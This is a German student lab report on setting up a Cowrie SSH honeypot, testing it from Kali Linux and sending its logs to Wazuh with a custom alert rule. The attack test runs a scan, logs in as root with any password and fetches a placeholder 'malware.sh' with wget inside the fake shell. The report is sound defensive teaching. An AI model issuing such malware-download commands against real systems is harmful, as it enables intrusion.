# Aufgabe 4 – Honeypots

**Modul 182** · **Stufe:** A

---

## 1. Ziel

In diesem Auftrag soll ein Honeypot installiert, getestet und ans bestehende
Monitoring angebunden werden. Ein Honeypot ist ein Fake-System, das für normale
Benutzer keinen Nutzen hat. Greift trotzdem jemand darauf zu, ist das mit hoher
Wahrscheinlichkeit ein Angreifer. Laut Theorie macht ein Honeypot nur Sinn, wenn
dahinter ein Monitoring steht, das alarmieren kann. Deshalb binde ich den
Honeypot am Schluss an mein Wazuh aus Aufgabe 3 an.

---

## 2. Gewählter Honeypot: Cowrie

Ich habe mich für **Cowrie** entschieden. Cowrie ist ein Medium-Interaction-
Honeypot für SSH und Telnet. Der Angreifer kann sich scheinbar einloggen und
bekommt eine Fake-Shell. Cowrie nimmt dabei fast jedes Passwort an und
protokolliert jeden Login-Versuch und jeden eingegebenen Befehl, ohne dass
wirklich etwas ausgeführt wird.

Warum Cowrie:
- Steht auf der empfohlenen Liste.
- SSH ist ein typisches Angriffsziel, passt gut zu meinem Lab.
- Lässt sich sauber an Wazuh anbinden.

---

## 3. Lab-Umgebung

Alle VMs laufen in VMware Workstation im **NAT**-Netz (192.168.3.0/24).

| System            | IP              | Rolle                          |
|-------------------|-----------------|--------------------------------|
| Honeypot-VM       | 192.168.3.133   | Ubuntu Server 26.04 mit Cowrie |
| Wazuh-Manager     | 192.168.3.130   | Monitoring / Dashboard         |
| Kali Linux        | 192.168.3.131   | Angreifer                      |

Der Honeypot läuft bewusst auf einer **eigenen, neuen VM** und nicht auf dem
gehärteten Server aus Aufgabe 2. Ein Honeypot soll angegriffen werden – das
gehört nicht auf ein produktives System. In der Praxis stellt man Honeypots
isoliert auf (z. B. eigenes VLAN oder DMZ).

---

## 4. Installation

### 4.1 Neue VM vorbereiten

Neue Ubuntu-Server-VM `m182-honeypot` erstellt (1 CPU, 2 GB RAM, NAT, OpenSSH
beim Setup mitinstalliert). Danach aktualisiert und IP ermittelt:

```bash
sudo apt update && sudo apt upgrade -y
ip a        # → 192.168.3.133
```

![image](/images/A04_ip_a.png)

### 4.2 Echten SSH-Dienst auf Port 22222 verschieben

Port 22 soll später der Honeypot bekommen. Deshalb den echten SSH-Dienst auf
einen anderen Port legen (in der VMware-Konsole, nicht per SSH, um sich nicht
auszusperren):

```bash
sudo nano /etc/ssh/sshd_config   # Port 22 → Port 22222
sudo systemctl restart ssh.socket ssh
sudo ss -tlnp | grep ssh         # bestätigt Port 22222
```

Danach ist die Administration über `ssh -p 22222` möglich.

![image](/images/A04_ss_tlnp_ssh_22222.png)

### 4.3 Cowrie installieren

Pakete installiert und eigenen Benutzer `cowrie` angelegt (Cowrie startet bewusst
nicht als root):

```bash
sudo apt install -y python3-pip python3-venv libssl-dev libffi-dev \
    build-essential libpython3-dev python3-minimal
sudo adduser --disabled-password cowrie
```

Cowrie als dieser Benutzer in einer Python-venv installiert und gestartet:

```bash
sudo su - cowrie
mkdir ~/my-honeypot && cd ~/my-honeypot
python3 -m venv cowrie-env
source cowrie-env/bin/activate
python -m pip install --upgrade pip
python -m pip install cowrie
cowrie init      # legt Konfiguration und Log-Ordner an
cowrie start
cowrie status    # läuft, lauscht auf Port 2222
```

![image](/images/A04_cowrie_running.png)

### 4.4 Port 22 auf Cowrie umleiten

Cowrie hört auf 2222. Damit ein Angreifer wie erwartet über den normalen
SSH-Port 22 im Honeypot landet, eine NAT-Regel gesetzt:

```bash
sudo iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222
sudo iptables -t nat -L -n       # REDIRECT tcp dpt:22 redir ports 2222
```


![image](/images/A04_ssh_redirect_2222.png)

Hinweis: Die Regel gilt nur bis zum Neustart. Für das Lab ausreichend.

---

## 5. Test / Angriff von Kali

### 5.1 Scan

```bash
nmap -sV -p 22 192.168.3.133
```

Nmap meldet auf Port 22 einen OpenSSH-Dienst – von aussen sieht der Honeypot aus
wie ein normaler Server.

### 5.2 Login und Befehle

Vom Kali aus auf Port 22 eingeloggt. Cowrie akzeptiert den Login und wirft eine
Fake-Shell aus (`root@svr04`). Dort typische Angreifer-Befehle abgesetzt:

```bash
ssh root@192.168.3.133
# Passwort beliebig → Login akzeptiert
whoami
ls -la
wget http://example.com/malware.sh
exit
```

![image](/images/A04_successful_login_fake_shell.png)

Die Befehle werden nur simuliert, es passiert auf dem echten System nichts.

### 5.3 Protokollierung im Honeypot

In den Cowrie-Logs (`var/log/cowrie/cowrie.log` bzw. `cowrie.json`) ist jeder
Zugriff festgehalten. Erkennbar sind:

- **Source-IP** und **Source-Port** des Angreifers (meine Kali-IP)
- **Benutzername** und **Passwort** jedes Login-Versuchs
- jeder eingegebene **Befehl**

Das ist genau der Nutzen eines Honeypots: Er liefert saubere Informationen über
den Angreifer, weil hier eben kein normaler Betrieb stattfindet.

---

## 6. Anbindung ans Monitoring (Wazuh)

Ein Honeypot ohne Monitoring bringt nichts. Deshalb die Cowrie-Logs an den
Wazuh-Manager aus Aufgabe 3 angebunden.

### 6.1 Wazuh-Agent installieren

Über **Agents → Deploy new agent** im Dashboard den fertigen Befehl generiert und
auf der Honeypot-VM ausgeführt. Agent erscheint als `honeypot` (agent.id 003),
Status *Active*.

*Hinweis zu Ubuntu 26.04:* Für diesen Auftrag war kein SCA-Workaround nötig (wie
noch in Aufgabe 3). Es geht hier nur ums Lesen der Log-Datei, dafür ist die
Ubuntu-Version egal.

### 6.2 Agent die Cowrie-Logs lesen lassen

In der `/var/ossec/etc/ossec.conf` auf dem Honeypot die JSON-Log-Datei als Quelle
eingetragen:

```xml
<localfile>
  <log_format>json</log_format>
  <location>/home/cowrie/my-honeypot/var/log/cowrie/cowrie.json</location>
</localfile>
```

Danach `sudo systemctl restart wazuh-agent`.

### 6.3 Eigene Regel 100200

Auf dem Manager über den Regel-Editor im Dashboard (**Server Management → Rules →
Manage rules files → `local_rules.xml`**) eine eigene Regel erstellt:

```xml
<group name="cowrie,honeypot,">
  <rule id="100200" level="10">
    <decoded_as>json</decoded_as>
    <field name="eventid">cowrie.login.success</field>
    <description>Honeypot: Angreifer hat sich im Cowrie eingeloggt</description>
  </rule>
</group>
```

Die Regel feuert mit **Level 10**, sobald im Cowrie-Log ein erfolgreicher Login
auftaucht. Ein Login auf einem Honeypot bedeutet immer einen Angreifer, deshalb
ist die hohe Stufe gerechtfertigt.

### 6.4 Alarm-Test

Nochmal von Kali aus eingeloggt und im Dashboard unter **Threat Hunting**
gefiltert. Ergebnis:

- **rule.id 100200**, **rule.level 10**
- Beschreibung „Honeypot: Angreifer hat sich im Cowrie eingeloggt"
- Agent `honeypot`, mit meiner Kali-IP als Quelle

Der Alarm erscheint zuverlässig bei jedem Login.
![image](/images/A04_rule_event_triggered.png)

---

## 7. Erkenntnisse / Fazit

- Cowrie ist schnell aufgesetzt und liefert sofort brauchbare Daten: IP, Port,
  Benutzername, Passwort und alle Befehle des Angreifers.
- Der eigentliche Mehrwert entsteht erst mit dem Monitoring dahinter. Durch die
  Anbindung an Wazuh und die eigene Regel wird aus einem stillen Log ein aktiver
  Alarm.
- Weil ein Honeypot keinen produktiven Nutzen hat, ist jeder Zugriff
  verdächtig. Das macht die Auswertung viel einfacher als bei einem echten
  System, wo man Angriff und Normalbetrieb erst trennen muss.
- Sinnvoll einsetzbar wäre ein Honeypot z. B. in einem separaten Netzsegment, um
  Angreifer früh zu erkennen, die sich im Netz umschauen – bevor sie ein echtes
  System finden.